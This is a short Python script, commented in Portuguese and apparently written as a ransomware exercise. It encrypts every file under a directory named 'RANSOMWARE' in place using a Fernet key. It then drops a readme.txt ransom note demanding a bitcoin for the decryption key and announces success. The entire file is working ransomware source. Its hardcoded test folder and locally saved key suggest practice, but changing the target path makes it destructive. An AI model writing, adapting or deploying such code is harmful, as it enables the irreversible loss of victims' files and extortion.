

from cryptography.fernet import Fernet
import os

 #gerar uma chave de criptografia e salvar#

def gerar_chave():
    key = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(key)

#carregar a chave de criptografia do arquivo#

def carregar_chave():
    return open("chave.key", "rb").read()

#3 criptografar um unico arquivo#

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_criptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)

#4 encontrar arquivos para criptografar#
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome not in ("ransomware.py", "descriptografar.py") and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#mensagem resgate#
def criar_mensagem_resgate():
    with open("readme.txt", "w") as file:
        file.write("Seus arquivos foram criptografados. Para descriptografá-los, você precisa da chave de criptografia.\n")
        file.write("Envie um bitcoin para o endereço fornecido junto ao comprovante.\n")
        file.write("Após o pagamento, você receberá a chave de descriptografia.\n")


#execução do ransomware#
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("RANSOMWARE")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado com sucesso. Seus arquivos foram criptografados.")
    
if __name__ == "__main__":
    main()